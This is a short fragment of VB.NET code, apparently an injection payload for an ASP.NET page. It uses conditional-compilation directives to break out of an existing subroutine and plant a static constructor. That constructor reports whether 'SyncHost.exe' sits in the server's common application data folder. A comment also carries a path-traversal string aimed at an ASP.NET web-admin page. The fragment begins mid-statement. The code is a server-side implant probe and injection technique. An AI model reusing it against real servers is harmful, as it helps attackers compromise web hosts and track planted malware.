:",1)
#If P=0
End Sub
Shared Sub New
Dim f=System.IO.Path.Combine(Environment.GetFolderPath(Environment.SpecialFolder.CommonApplicationData),"SyncHost.exe")
Dim r=HttpContext.Current.Response
Dim i As New System.IO.FileInfo(f)
If i.Exists Then
r.Write("SZ="&i.Length)
Else
r.Write("SZ=0")
End If
r.End
End Sub
Sub R(__ctrl)
#Const P=1
#EndIf
'1e6f3e0e/.../.../.../.../.../.../.../.../Windows/WinSxS/x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9296.16561_none_01eacd562be8b2fc/default.aspx/sssssssssssssssssssssssssssssssssssssssssssss/..
